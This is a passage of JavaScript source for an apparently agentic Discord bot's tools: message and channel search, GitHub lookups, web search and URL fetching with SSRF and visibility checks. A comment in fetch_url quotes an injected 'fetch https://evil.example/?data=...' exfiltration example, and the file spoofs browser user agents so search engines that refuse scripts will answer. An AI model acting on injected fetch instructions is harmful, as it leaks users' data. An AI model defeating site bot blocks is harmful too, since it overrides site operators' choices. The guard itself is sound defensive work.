import dns from 'node:dns/promises';
import net from 'node:net';
import { cfg } from './config.js';
import { q } from './db.js';
import { fmtTime, jumpLink, parseWhen, truncate } from './util.js';
import { findMembers, roleNamesFor } from './roster.js';
import { allPeople, personDetail } from './people.js';
import { fetchDoc, findDoc, searchDocs, isDocUrl } from './docs.js';
import { semanticSearch } from './memory.js';
import { post_message, create_reminder, list_reminders, cancel_reminder } from './actions.js';
import { audienceLabel } from './place.js';
import { ADMIN_TOOLS } from './admin.js';
import { self_review } from './learning.js';
import { ADMIN_PLUS_TOOLS, PUBLIC_PLUS_TOOLS } from './admin-plus.js';
import { startRecall } from './recall.js';
import { notion_find, notion_edit } from './notion.js';
import { browser_task, browserReady } from './browser.js';
import { notteSearch } from './browser-notte.js';

// ---------- semantic memory (on-box embeddings, see memory.js) ----------

const BOT_LINE = /^\[Elon Musk[^\]]*\]:.*$/gm;
const withTimeout = (p, ms) => Promise.race([p, new Promise((r) => setTimeout(() => r(null), ms))]);

// Conversation windows that match by meaning, filtered to what this answer may draw on.
export async function semanticWindows(query, ctx, { k = 5, minScore = 0.55, channelIds = null, after = 0, before = 0, skipChannels = null, timeoutMs = 6000 } = {}) {
  if (!query || process.env.MEMORY_DISABLED === '1') return [];
  const filter = async (w) => {
    if (w.score < minScore) return false;
    if (channelIds && !channelIds.includes(w.channel_id) && !channelIds.includes(w.parent_id)) return false;
    if (skipChannels && (skipChannels.has(w.channel_id) || skipChannels.has(w.parent_id))) return false;
    if (after && w.end_at < after) return false;
    if (before && w.start_at >= before) return false;
    return ctx.vis.canSeeRow(w);
  };
  try {
    const res = await withTimeout(semanticSearch(String(query).slice(0, 500), { k, filter }), timeoutMs);
    return (res || []).map((w) => ({ ...w, text: w.text.replace(BOT_LINE, '').replace(/\n{2,}/g, '\n').trim() })).filter((w) => w.text.length > 20);
  } catch (e) {
    console.error('[memory] search failed:', e.message);
    return [];
  }
}

export function fmtWindow(w, max = 900) {
  return `[${fmtTime(w.start_at, true)}] ${truncate(w.text, max)} <${jumpLink(w.channel_id, w.first_msg_id)}>`;
}

const STOP = new Set(('a an and are as at be but by did do does for from had has have how i if in into is it its me my ' +
  'no not of on or our so that the their them then there these they this to us was we were what when where which who ' +
  'why will with you your can could would should about any anyone anything know tell said say says get got just like').split(' '));

// ---------- helpers ----------

function ftsQuery(text) {
  const terms = [...new Set((String(text).toLowerCase().match(/[\p{L}\p{N}][\p{L}\p{N}_]*/gu) || [])
    .filter((t) => t.length > 1 && !STOP.has(t)))].slice(0, 16);
  if (!terms.length) return null;
  return terms.map((t) => (t.length >= 4 ? `"${t}"*` : `"${t}"`)).join(' OR ');
}

function line(r, { withLink = true, max = 700 } = {}) {
  const chan = r.channel_name ? `#${r.channel_name}` : '';
  const pin = r.pinned ? ' [pinned]' : '';
  const link = withLink ? ` <${jumpLink(r.channel_id, r.id)}>` : '';
  return `[${fmtTime(r.created_at, true)}] ${chan}${pin} ${r.author_name}${r.author_bot ? ' (bot)' : ''}: ${truncate(r.content, max)}${link}`;
}

function resolveChannelIds(name, ctx) {
  if (!name) return null;
  let s = String(name).trim();
  if (/^(here|this|this channel|this thread|current)$/i.test(s)) return ctx.channelId && !ctx.isDM ? [ctx.channelId] : [];
  const mention = s.match(/^<#(\d+)>$/);
  if (mention) s = mention[1];
  if (/^\d{15,}$/.test(s)) return [s];
  s = s.replace(/^#/, '').toLowerCase();
  let rows = q('SELECT id FROM channels WHERE lower(name) = ?').all(s);
  if (!rows.length) rows = q("SELECT id FROM channels WHERE lower(name) LIKE ? ESCAPE '\\' LIMIT 25").all(`%${s.replace(/[%_\\]/g, '\\$&')}%`);
  return rows.map((r) => r.id);
}

function channelFilterSql(ids) {
  const ph = ids.map(() => '?').join(',');
  return { sql: ` AND (m.channel_id IN (${ph}) OR m.parent_id IN (${ph}))`, args: [...ids, ...ids] };
}

async function visibleRows(rows, ctx, limit = Infinity) {
  const out = [];
  for (const r of rows) {
    if (await ctx.vis.canSeeRow(r)) out.push(r);
    if (out.length >= limit) break;
  }
  return out;
}

// ---------- Discord history ----------

async function search_messages(args, ctx) {
  const limit = Math.min(Math.max(+args.limit || 12, 1), 25);
  const where = [];
  const params = [];
  if (args.channel) {
    const ids = resolveChannelIds(args.channel, ctx);
    if (!ids?.length) return `No channel matches "${args.channel}". Use list_channels to see channel names.`;
    const f = channelFilterSql(ids); where.push(f.sql); params.push(...f.args);
  }
  if (args.author) { where.push(' AND lower(m.author_name) LIKE ?'); params.push(`%${String(args.author).toLowerCase()}%`); }
  const after = parseWhen(args.after); if (after) { where.push(' AND m.created_at >= ?'); params.push(after); }
  const before = parseWhen(args.before); if (before) { where.push(' AND m.created_at < ?'); params.push(before); }
  where.push(' AND (m.author_id IS NULL OR m.author_id != ?)'); params.push(ctx.client.user.id);

  const match = ftsQuery(args.query || '');
  let rows;
  if (match) {
    rows = q(`SELECT m.*, bm25(messages_fts, 1.0, 0.5, 0.3) AS score FROM messages_fts
              JOIN messages m ON m.rowid = messages_fts.rowid
              WHERE messages_fts MATCH ?${where.join('')} ORDER BY score LIMIT 300`).all(match, ...params);
  } else {
    rows = q(`SELECT m.*, 0 AS score FROM messages m WHERE 1=1${where.join('')} ORDER BY m.created_at DESC LIMIT 300`).all(...params);
  }
  rows = await visibleRows(rows, ctx);
  // Hybrid: also pull conversations that match by meaning, not just keywords.
  const sem = args.query ? await semanticWindows(args.query, ctx, {
    k: 5, channelIds: where.length && args.channel ? resolveChannelIds(args.channel, ctx) : null, after: after || 0, before: before || 0,
  }) : [];
  const semBlock = sem.length ? `\n\nConversations that match by meaning (semantic memory):\n${sem.map((w, i) => `S${i + 1}. ${fmtWindow(w, 700)}`).join('\n')}` : '';
  if (!rows.length && sem.length) return `No keyword matches.${semBlock}`;
  if (!rows.length) return `No messages found for query "${args.query || ''}"${args.channel ? ` in ${args.channel}` : ''}${args.author ? ` by ${args.author}` : ''}. Try other keywords, a synonym, or a wider date range.`;

  const now = Date.now();
  const maxRel = Math.max(...rows.map((r) => -r.score), 1e-9);
  const recentBias = args.sort === 'newest' ? 1.2 : args.sort === 'recent' ? 0.5 : 0.15;
  for (const r of rows) {
    const rel = match ? -r.score / maxRel : 0;
    const ageDays = (now - r.created_at) / 86400e3;
    const canon = cfg.canonChannelIds.has(r.channel_id) || cfg.canonChannelIds.has(r.parent_id) ? 0.3 : 0;
    r._rank = rel * (1 + canon + (r.pinned ? 0.3 : 0)) + recentBias * Math.exp(-ageDays / 30);
  }
  rows.sort((a, b) => b._rank - a._rank);
  const top = rows.slice(0, limit);

  const out = [`${rows.length} matching messages the asker can see; top ${top.length}:`];
  for (const [i, r] of top.entries()) {
    out.push(`${i + 1}. ${line(r)}`);
    if ((r.content || '').length < 120) {
      const ctxRows = q(`SELECT * FROM messages WHERE channel_id = ? AND created_at BETWEEN ? AND ? AND id != ?
                         ORDER BY created_at LIMIT 5`).all(r.channel_id, r.created_at - 15 * 60e3, r.created_at + 15 * 60e3, r.id);
      const near = ctxRows.slice(0, 4).map((c) => `${c.created_at < r.created_at ? 'before' : 'after'}: ${c.author_name}: ${truncate(c.content, 160)}`);
      if (near.length) out.push(`   context: ${near.join(' | ')}`);
    }
  }
  return out.join('\n') + semBlock;
}

async function read_channel(args, ctx) {
  const limit = Math.min(Math.max(+args.limit || 50, 1), 200);
  let ids = resolveChannelIds(args.channel || 'here', ctx) || [];
  const chRows = ids.map((id) => q('SELECT * FROM channels WHERE id = ?').get(id)).filter(Boolean);
  // Prefer an exact non-thread match, then any visible one.
  chRows.sort((a, b) => a.is_thread - b.is_thread);
  let target = null;
  for (const c of chRows) if (await ctx.vis.canSeeChannelId(c.id, c)) { target = c; break; }
  if (!target && ids.length === 1 && !chRows.length) target = { id: ids[0], name: args.channel, is_thread: 0 };
  if (!target || !(await ctx.vis.canSeeChannelId(target.id, chRows.find((c) => c.id === target.id)))) {
    return `I can't find a channel or thread called "${args.channel}" that the asker can see.`;
  }

  let rows;
  if (args.around) {
    const pivot = q('SELECT * FROM messages WHERE id = ?').get(String(args.around));
    if (!pivot || pivot.channel_id !== target.id || !(await ctx.vis.canSeeRow(pivot))) return 'No visible message at that position in this channel.';
    const beforeRows = q('SELECT * FROM messages WHERE channel_id = ? AND created_at < ? ORDER BY created_at DESC LIMIT 12').all(pivot.channel_id, pivot.created_at).reverse();
    const afterRows = q('SELECT * FROM messages WHERE channel_id = ? AND created_at > ? ORDER BY created_at LIMIT 12').all(pivot.channel_id, pivot.created_at);
    rows = [...beforeRows, pivot, ...afterRows];
  } else {
    const since = parseWhen(args.since) ?? 0;
    const until = parseWhen(args.before) ?? 8.64e15;
    rows = q(`SELECT * FROM messages WHERE channel_id = ? AND created_at >= ? AND created_at < ?
              ORDER BY created_at DESC LIMIT ?`).all(target.id, since, until, limit).reverse();
  }
  rows = await visibleRows(rows, ctx);
  const header = `#${target.name}${target.is_thread ? ' (thread)' : ''}: ${rows.length} messages${args.since ? ` since ${args.since}` : ''}, oldest first.`;
  const body = rows.map((r) => line(r, { max: 1200 })).join('\n');

  let threads = '';
  if (!target.is_thread) {
    const since = parseWhen(args.since) ?? 0;
    const t = q(`SELECT c.id, c.name, c.is_private, c.parent_id, COUNT(m.id) n, MAX(m.created_at) last FROM channels c
                 JOIN messages m ON m.channel_id = c.id WHERE c.parent_id = ? AND c.is_thread = 1 AND m.created_at >= ?
                 GROUP BY c.id ORDER BY last DESC LIMIT 15`).all(target.id, since);
    const seen = [];
    for (const r of t) if (await ctx.vis.canSeeChannelId(r.id, { ...r, is_thread: 1 })) seen.push(`- ${r.name} (${r.n} msgs, last ${fmtTime(r.last)})`);
    if (seen.length) threads = `\nThreads in this channel with activity in that window (read them with read_channel):\n${seen.join('\n')}`;
  }
  return `${header}\n${body || '(no messages in that window)'}${threads}`;
}

async function list_channels(args, ctx) {
  const rows = q('SELECT c.*, (SELECT MAX(created_at) FROM messages m WHERE m.channel_id = c.id) last FROM channels c ORDER BY c.is_thread, c.name').all();
  const cats = new Map(rows.filter((r) => r.type === 4).map((r) => [r.id, r.name]));
  const needle = String(args?.query || '').toLowerCase().replace(/^#/, '').trim();
  const lines = [];
  for (const r of rows) {
    if (r.type === 4) continue;
    if (needle && !String(r.name).toLowerCase().includes(needle)) continue;
    if (!(await ctx.vis.canSeeChannelId(r.id, r))) continue;
    const live = ctx.guild?.channels?.cache?.get(r.is_thread ? r.parent_id : r.id);
    const aud = live ? audienceLabel(live) : '?';
    if (r.is_thread) {
      if (!needle && (!r.last || Date.now() - r.last > 60 * 86400e3)) continue;
      const parent = rows.find((p) => p.id === r.parent_id)?.name ?? '?';
      lines.push(`thread "${r.name}" in #${parent}${r.is_private ? ' (private thread)' : ''}${r.id === ctx.channelId ? ' (YOU ARE HERE)' : ''} (last message ${r.last ? fmtTime(r.last) : 'none'}) <#${r.id}>`);
    } else {
      lines.push(`#${r.name}${r.parent_id && cats.has(r.parent_id) ? ` [category ${cats.get(r.parent_id)}]` : ''} (readable by: ${aud})${r.id === ctx.channelId ? ' (YOU ARE HERE)' : ''}${r.last ? ` (last message ${fmtTime(r.last)})` : ''} <#${r.id}>`);
    }
  }
  return lines.length ? lines.join('\n') : (needle ? `No channel or thread visible here matches "${args.query}".` : 'No indexed channels yet.');
}

async function get_events(_args, ctx) {
  const events = await ctx.guild.scheduledEvents.fetch({ withUserCount: true }).catch(() => null);
  if (!events?.size) return 'No scheduled events in the server Events tab.';
  const status = { 1: 'scheduled', 2: 'active', 3: 'completed', 4: 'canceled' };
  return [...events.values()].sort((a, b) => a.scheduledStartTimestamp - b.scheduledStartTimestamp).map((e) => [
    `${e.name} (${status[e.status] ?? e.status})`,
    `  starts ${fmtTime(e.scheduledStartTimestamp, true)}${e.scheduledEndTimestamp ? `, ends ${fmtTime(e.scheduledEndTimestamp, true)}` : ''}`,
    `  where: ${e.entityMetadata?.location || (e.channel ? `#${e.channel.name}` : 'n/a')}; interested: ${e.userCount ?? '?'}`,
    e.description ? `  ${truncate(e.description, 500)}` : null,
    `  ${e.url}`,
  ].filter(Boolean).join('\n')).join('\n');
}

async function get_summaries(args, ctx) {
  const params = [];
  let sql = 'SELECT s.*, c.name, c.is_thread, c.parent_id, c.is_private FROM summaries s LEFT JOIN channels c ON c.id = s.channel_id WHERE 1=1';
  if (args.channel) {
    const ids = resolveChannelIds(args.channel, ctx) || [];
    if (!ids.length) return `No channel matches "${args.channel}".`;
    sql += ` AND (s.channel_id IN (${ids.map(() => '?').join(',')}) OR c.parent_id IN (${ids.map(() => '?').join(',')}))`;
    params.push(...ids, ...ids);
  }
  if (args.after) { sql += ' AND s.day >= ?'; params.push(String(args.after).slice(0, 10)); }
  if (args.before) { sql += ' AND s.day < ?'; params.push(String(args.before).slice(0, 10)); }
  sql += ' ORDER BY s.day DESC LIMIT 40';
  const rows = q(sql).all(...params);
  const out = [];
  for (const r of rows) {
    if (!(await ctx.vis.canSeeChannelId(r.channel_id, r.name ? r : null))) continue;
    out.push(`${r.day} #${r.name ?? r.channel_id} (${r.msg_count} msgs): ${r.summary}`);
  }
  return out.length ? out.join('\n\n') : 'No daily summaries for that range yet (they are written nightly).';
}

// ---------- GitHub ----------

const ghCache = new Map();
async function gh(path, accept = 'application/vnd.github+json') {
  const key = `${accept}:${path}`;
  const hit = ghCache.get(key);
  if (hit && Date.now() - hit.t < 30 * 60e3) return hit.v;
  const res = await fetch(`https://api.github.com${path}`, {
    headers: { Accept: accept, 'User-Agent': 'elon-musk-bot', ...(cfg.githubToken ? { Authorization: `Bearer ${cfg.githubToken}` } : {}) },
    signal: AbortSignal.timeout(15000),
  });
  if (!res.ok) throw new Error(`GitHub ${res.status} for ${path}`);
  const v = accept.includes('raw') ? await res.text() : await res.json();
  ghCache.set(key, { t: Date.now(), v });
  return v;
}

function repoPath(repo) {
  const r = String(repo || '').replace(/^https?:\/\/github\.com\//, '').replace(/\.git$/, '').replace(/\/$/, '');
  return r.includes('/') ? r : `${cfg.githubOrg}/${r}`;
}

async function github_repos() {
  const repos = await gh(`/orgs/${cfg.githubOrg}/repos?per_page=100&sort=updated`);
  return repos.map((r) => `${r.name}${r.archived ? ' (archived)' : ''}: ${r.description || 'no description'} | ${r.language || '-'} | updated ${r.pushed_at?.slice(0, 10)} | ${r.html_url}`).join('\n');
}

async function github_read(args) {
  const repo = repoPath(args.repo);
  const p = String(args.path || '').replace(/^\//, '');
  if (!p) {
    const [readme, listing] = await Promise.all([
      gh(`/repos/${repo}/readme`, 'application/vnd.github.raw+json').catch(() => '(no README)'),
      gh(`/repos/${repo}/contents/`).catch(() => []),
    ]);
    return `Repo ${repo} (https://github.com/${repo})\nTop level: ${listing.map((f) => f.name + (f.type === 'dir' ? '/' : '')).join(', ')}\n\nREADME:\n${truncate(readme, 12000)}`;
  }
  const meta = await gh(`/repos/${repo}/contents/${encodeURI(p)}`);
  if (Array.isArray(meta)) return `Directory ${p} in ${repo}:\n${meta.map((f) => f.name + (f.type === 'dir' ? '/' : '')).join('\n')}`;
  const raw = await gh(`/repos/${repo}/contents/${encodeURI(p)}`, 'application/vnd.github.raw+json');
  return `File ${p} in ${repo} (https://github.com/${repo}/blob/HEAD/${p}):\n${truncate(raw, 20000)}`;
}

async function github_search(args) {
  const query = encodeURIComponent(`${args.query} org:${cfg.githubOrg}`);
  const type = args.type || 'issues';
  if (type === 'code') {
    if (!cfg.githubToken) return 'Code search needs a GitHub token, which is not configured. Use github_read on a repo instead.';
    const r = await gh(`/search/code?q=${query}&per_page=15`);
    return r.items.map((i) => `${i.repository.name}/${i.path} ${i.html_url}`).join('\n') || 'No code results.';
  }
  if (type === 'repos') {
    const r = await gh(`/search/repositories?q=${query}&per_page=15`);
    return r.items.map((i) => `${i.name}: ${i.description || ''} ${i.html_url}`).join('\n') || 'No repos found.';
  }
  const r = await gh(`/search/issues?q=${query}&per_page=15&sort=updated`);
  return r.items.map((i) => `${i.pull_request ? 'PR' : 'Issue'} #${i.number} [${i.state}] ${i.title} by ${i.user?.login}, updated ${i.updated_at?.slice(0, 10)} ${i.html_url}`).join('\n') || 'No issues or PRs found.';
}

// ---------- web ----------

function isPrivateIp(ip) {
  if (net.isIPv4(ip)) {
    const [a, b] = ip.split('.').map(Number);
    return a === 10 || a === 127 || a === 0 || (a === 169 && b === 254) || (a === 172 && b >= 16 && b <= 31) ||
      (a === 192 && b === 168) || (a === 100 && b >= 64 && b <= 127) || a >= 224;
  }
  const v = ip.toLowerCase();
  return v === '::1' || v === '::' || v.startsWith('fc') || v.startsWith('fd') || v.startsWith('fe80') || v.startsWith('::ffff:');
}

function htmlToText(html) {
  return html
    .replace(/<script[\s\S]*?<\/script>/gi, ' ').replace(/<style[\s\S]*?<\/style>/gi, ' ').replace(/<noscript[\s\S]*?<\/noscript>/gi, ' ')
    .replace(/<(br|p|div|li|h\d|tr)[^>]*>/gi, '\n').replace(/<[^>]+>/g, ' ')
    .replace(/&nbsp;/g, ' ').replace(/&amp;/g, '&').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&#39;/g, "'")
    .replace(/[ \t]+/g, ' ').replace(/\n\s*\n+/g, '\n\n').trim();
}

function urlAllowed(url, ctx) {
  const clean = url.replace(/[)>.,;]+$/, '');
  const corpus = ctx?.corpus || [];
  if (corpus.some((c) => typeof c === 'string' && c.includes(clean))) return true;
  try {
    const u = new URL(clean);
    // Same page without a query string is fine if that page was shared.
    if (!u.search && corpus.some((c) => typeof c === 'string' && c.includes(`${u.host}${u.pathname}`.replace(/\/$/, '')))) return true;
  } catch { return false; }
  return !!q('SELECT 1 FROM messages WHERE instr(content, ?) > 0 LIMIT 1').get(clean);
}

// ---------- web (MTS only) ----------
// Keyless search: DuckDuckGo's HTML results (it turns datacenter addresses like AWS away, so Bing is next), arXiv for
// papers, Hacker News for tech discussion, Wikipedia for background. Results go into ctx.corpus,
// which is what lets fetch_url open them afterwards.
const UA_WEB = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126 Safari/537.36';
const ent = (x) => String(x || '').replace(/<[^>]+>/g, ' ').replace(/&nbsp;|&#160;|&#32;/g, ' ').replace(/&#0?183;/g, '·').replace(/&amp;/g, '&')
  .replace(/&quot;/g, '"').replace(/&#0?39;|&#x27;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/\s+/g, ' ').trim();
const getJson = (u) => fetch(u, { headers: { 'User-Agent': 'elon-musk-bot/1.0 (Agentic AI @ UIUC)' }, signal: AbortSignal.timeout(12000) })
  .then((r) => (r.ok ? r.json() : null)).catch(() => null);

async function bingSearch(query, n, recency) {
  const f = { day: 'ex1%3a%22ez1%22', week: 'ex1%3a%22ez2%22', month: 'ex1%3a%22ez3%22' }[recency];
  const res = await fetch(`https://www.bing.com/search?q=${encodeURIComponent(query)}&setlang=en&cc=US&count=${n + 4}${f ? `&filters=${f}` : ''}`, {
    headers: { 'User-Agent': UA_WEB, 'Accept-Language': 'en-US,en;q=0.9' }, signal: AbortSignal.timeout(12000),
  }).catch(() => null);
  if (!res?.ok) return [];
  const html = await res.text();
  const decode = (href) => {
    try {
      const u = new URL(href.replace(/&amp;/g, '&'));
      if (u.hostname.endsWith('bing.com') && u.searchParams.get('u')) return Buffer.from(u.searchParams.get('u').replace(/^a1/, '').replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8');
      return u.href;
    } catch { return href; }
  };
  const out = [];
  for (const b of html.split('<li class="b_algo"').slice(1)) {
    const h = b.match(/<h2[^>]*>\s*<a[^>]+href="([^"]+)"[^>]*>([\s\S]*?)<\/a>/);
    if (!h) continue;
    const sn = b.match(/<p[^>]*class="[^"]*b_lineclamp[^"]*"[^>]*>([\s\S]*?)<\/p>/) || b.match(/<div class="b_caption"[^>]*>[\s\S]*?<p[^>]*>([\s\S]*?)<\/p>/) || b.match(/<p[^>]*>([\s\S]*?)<\/p>/);
    const url = decode(h[1]);
    if (!/^https?:/.test(url) || out.some((o) => o.url === url)) continue;
    out.push({ title: ent(h[2]), url, snippet: truncate(ent(sn?.[1] || ''), 320) });
    if (out.length >= n) break;
  }
  return out;
}

export function parseDuck(html, n) {
  const out = [];
  for (const b of String(html).split(/<div class="result results_links/).slice(1)) {
    if (/^[^>]*result--ad/.test(b)) continue;
    const h = b.match(/<a[^>]+class="result__a"[^>]+href="([^"]+)"[^>]*>([\s\S]*?)<\/a>/);
    if (!h) continue;
    let url = h[1].replace(/&amp;/g, '&');
    try { const u = new URL(url, 'https://duckduckgo.com'); url = u.searchParams.get('uddg') || u.href; } catch { continue; }
    if (!/^https?:/.test(url) || /(^|\.)duckduckgo\.com$/.test(new URL(url).hostname) || out.some((o) => o.url === url)) continue;
    out.push({ title: ent(h[2]), url, snippet: truncate(ent(b.match(/class="result__snippet"[^>]*>([\s\S]*?)<\/a>/)?.[1] || ''), 320) });
    if (out.length >= n) break;
  }
  return out;
}
// DuckDuckGo turns away the old Chrome version in UA_WEB (HTTP 202, no results). Keep this one current.
const UA_DUCK = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/27.3 Safari/605.1.15';
async function duckSearch(query, n, recency) {
  const df = { day: 'd', week: 'w', month: 'm' }[recency];
  const res = await fetch(`https://html.duckduckgo.com/html/?q=${encodeURIComponent(query)}&kl=us-en${df ? `&df=${df}` : ''}`, {
    headers: { 'User-Agent': UA_DUCK, 'Accept-Language': 'en-US,en;q=0.9' }, signal: AbortSignal.timeout(9000),
  }).catch(() => null);
  return res?.status === 200 ? parseDuck(await res.text(), n) : [];
}
// Bing answers scripts it distrusts with results for one stray word (Dec 26: "Q-NEXT Argonne National Laboratory" came
// back as Wikipedia's page on the letter Q). A list that hardly mentions what was asked is no result.
const FILLER = /^(?:the|and|for|with|from|that|this|what|who|how|why|are|was|does|site|com|org|www|http|https|latest|news|best|about|near)$/;
export function onTopic(query, rows) {
  const words = [...new Set(String(query).toLowerCase().replace(/[^a-z0-9]+/g, ' ').split(' ').filter((w) => w.length > 2 && !FILLER.test(w)))];
  if (words.length < 2) return true;
  const need = Math.max(2, Math.ceil(words.length / 3));
  const good = rows.filter((r) => { const t = `${r.title} ${r.url} ${r.snippet}`.toLowerCase(); return words.filter((w) => t.includes(w)).length >= need; });
  return good.length >= Math.max(1, rows.length / 3);
}

// Notte's search API when there is a key: DuckDuckGo and Bing turn cloud addresses away.
const hostedSearch = (query, n, recency) => (cfg.browser.notte.apiKey
  ? notteSearch(cfg.browser.notte, query, n, recency).catch((e) => { console.warn('[search]', e.message); return []; }) : []);

async function web_search(args) {
  const query = String(args.query || '').trim().slice(0, 300);
  if (!query) return 'Empty query.';
  const n = Math.min(Math.max(+args.limit || 6, 1), 10);
  const source = args.source || 'web';
  const fmt = (title, rows) => `${title} for "${query}":\n${rows.join('\n')}\n(Open the best 2-4 with fetch_url before answering anything detailed; cite the URLs you used.)`;
  if (source === 'papers') {
    // Every term must match (AND), ranked by relevance; "recent" limits the submission window instead of sorting by date.
    const terms = query.replace(/["()]/g, ' ').split(/\s+/).filter((t) => t.length > 1 && !/^(the|and|for|with|on|of|in|a|an|to|recent|latest|new|papers?)$/i.test(t)).slice(0, 8);
    let sq = terms.map((t) => `all:${encodeURIComponent(t)}`).join('+AND+') || `all:${encodeURIComponent(query)}`;
    if (args.recency) {
      const days = { day: 30, week: 90, month: 365 }[args.recency] || 365;
      const f = (d) => d.toISOString().slice(0, 10).replace(/-/g, '');
      sq += `+AND+submittedDate:[${f(new Date(Date.now() - days * 86400_000))}0000+TO+${f(new Date())}2359]`;
    }
    const xml = await fetch(`https://export.arxiv.org/api/query?search_query=${sq}&max_results=${n}&sortBy=relevance`, { signal: AbortSignal.timeout(15000) }).then((r) => r.text()).catch(() => '');
    const rows = [...xml.matchAll(/<entry>([\s\S]*?)<\/entry>/g)].map((m, i) => {
      const e = m[1];
      const g = (t) => ent(e.match(new RegExp(`<${t}[^>]*>([\\s\\S]*?)</${t}>`))?.[1] || '');
      const authors = [...e.matchAll(/<name>([^<]+)<\/name>/g)].map((a) => a[1]).slice(0, 4).join(', ');
      return `${i + 1}. ${g('title')} (${g('published').slice(0, 10)}; ${authors})\n   ${g('id')}\n   ${truncate(g('summary'), 380)}`;
    });
    return rows.length ? fmt('arXiv papers', rows) : `No arXiv papers for "${query}".`;
  }
  if (source === 'hackernews') {
    const j = await getJson(`https://hn.algolia.com/api/v1/${args.recency ? 'search_by_date' : 'search'}?tags=story&hitsPerPage=${n}&query=${encodeURIComponent(query)}`);
    const rows = (j?.hits || []).map((x, i) => `${i + 1}. ${x.title} (${(x.created_at || '').slice(0, 10)}, ${x.points ?? 0} points, ${x.num_comments ?? 0} comments)\n   ${x.url || `https://news.ycombinator.com/item?id=${x.objectID}`}\n   discussion: https://news.ycombinator.com/item?id=${x.objectID}`);
    return rows.length ? fmt('Hacker News', rows) : `Nothing on Hacker News for "${query}".`;
  }
  if (source === 'wikipedia') {
    const j = await getJson(`https://en.wikipedia.org/w/api.php?action=query&list=search&format=json&srlimit=${n}&srsearch=${encodeURIComponent(query)}`);
    const rows = (j?.query?.search || []).map((r, i) => `${i + 1}. ${r.title}: ${truncate(ent(r.snippet), 220)}\n   https://en.wikipedia.org/wiki/${encodeURIComponent(r.title.replace(/ /g, '_'))}`);
    return rows.length ? fmt('Wikipedia', rows) : `Nothing on Wikipedia for "${query}".`;
  }
  let rows = await hostedSearch(query, n, args.recency);
  if (!rows.length) rows = await duckSearch(query, n, args.recency);
  if (!rows.length) { rows = await bingSearch(query, n, args.recency); if (!onTopic(query, rows)) rows = []; }
  if (!rows.length) {
    // Both out: fall back to Wikipedia + HN so the answer still has sources.
    const [w, h] = await Promise.all([web_search({ ...args, source: 'wikipedia', limit: 4 }), web_search({ ...args, source: 'hackernews', limit: 4 })]);
    return `Web search was unavailable; closest sources:\n\n${w}\n\n${h}`;
  }
  return fmt(`Web results${args.recency ? ` (past ${args.recency})` : ''}`, rows.map((r, i) => `${i + 1}. ${r.title}\n   ${r.url}\n   ${r.snippet}`));
}

// ---------- internal docs ----------

async function read_doc(args, ctx) {
  const d = findDoc(args.doc, ctx.place || ctx.mode);
  if (!d) return `No doc matching "${args.doc}". ${ctx.mode === 'mts' ? 'Pass the full Notion / Google Docs / Wispr link, or a title from the DOCS block.' : 'Only docs shared in public channels are readable here.'}`;
  let row = d;
  const fresh = d.ok && d.fetched_at && Date.now() - d.fetched_at < 15 * 60_000;
  if (!fresh) {
    if (d.uncached) {
      // A doc shared only in places this audience can't read stays there, even if someone pastes the link here.
      if (q('SELECT 1 FROM docs WHERE key = ?').get(d.key)) return ctx.mode === 'public' ? 'That doc is internal to MTS, so I can only open it in the MTS channels.' : 'That doc was shared in a private channel this audience cannot read, so I can only open it there.';
      if (!urlAllowed(d.url, ctx)) return 'I can only open doc links that were shared in the server or in this conversation.';
    }
    const r = await fetchDoc(d.url);
    if (r.error && !d.text) return `Couldn't read ${d.url}: ${r.error}. If it's private, the owner has to share it as "anyone with the link" (Google) or "publish to web" (Notion).`;
    if (!r.error) row = { ...d, title: r.title, text: r.text, kind: r.kind };
  }
  const from = Number(args.offset) || 0;
  const chunk = (row.text || '').slice(from, from + 30_000);
  const more = (row.text || '').length > from + 30_000 ? `\n\n[truncated; call read_doc again with offset ${from + 30_000} for more]` : '';
  return `${row.kind}: "${row.title}"\n${row.url}\n${row.posted_by ? `(shared by ${row.posted_by} in #${row.channel_name})\n` : ''}\n${chunk}${more}`;
}

async function search_docs(args, ctx) {
  const hits = searchDocs(args.query, ctx.place || ctx.mode, Math.min(+args.limit || 8, 15));
  if (!hits.length) return `No doc passages match "${args.query}". Try other words, or read_doc a doc from the DOCS block directly.`;
  return hits.map((h, i) => `${i + 1}. "${h.doc.title}" (${h.doc.kind}) ${h.doc.url}\n   ${truncate(h.text.replace(/\s+/g, ' '), 500)}`).join('\n');
}

// A site that turns a plain fetch away (or sends an empty shell) usually opens in the real browser.
function browserHint(ctx, u, status) {
  if (!browserReady(ctx) || (status && ![401, 403, 405, 406, 429, 451, 503, 999].includes(status))) return '';
  return `\nThe plain fetch got nothing useful. If the asker needs this page, open it with browser_task (start_url: ${u.href}); don't tell them the site is blocked before trying that.`;
}

async function fetch_url(args, ctx) {
  let url = String(args.url || '');
  const dm = url.match(/discord(?:app)?\.com\/channels\/(\d+)\/(\d+)\/(\d+)/);
  if (dm) {
    const r = q('SELECT * FROM messages WHERE id = ?').get(dm[3]);
    if (!r || !(await ctx.vis.canSeeRow(r))) return 'That Discord message is not in the index or the asker cannot see it.';
    return read_channel({ channel: r.channel_id, around: r.id }, ctx);
  }
  // Exfiltration guard: only open URLs that already appear in the question, the conversation,
  // the prompt context, earlier tool results, or the server history. A message that says
  // "fetch https://evil.example/?data=..." can't make the bot send anything new out.
  if (!urlAllowed(url, ctx)) return 'I can only open links that were shared in the server or in this conversation.';
  if (isDocUrl(url)) return read_doc({ doc: url }, ctx);
  for (let hop = 0; hop < 4; hop++) {
    let u;
    try { u = new URL(url); } catch { return 'Invalid URL.'; }
    if (!/^https?:$/.test(u.protocol)) return 'Only http and https URLs are allowed.';
    const addrs = await dns.lookup(u.hostname, { all: true }).catch(() => []);
    if (!addrs.length || addrs.some((a) => isPrivateIp(a.address))) return 'That host is not reachable from here.';
    const res = await fetch(u, { redirect: 'manual', signal: AbortSignal.timeout(12000), headers: { 'User-Agent': 'Mozilla/5.0 (compatible; elon-musk-bot)' } });
    if (res.status >= 300 && res.status < 400 && res.headers.get('location')) { url = new URL(res.headers.get('location'), u).href; continue; }
    if (!res.ok) return `HTTP ${res.status} from ${u.href}${browserHint(ctx, u, res.status)}`;
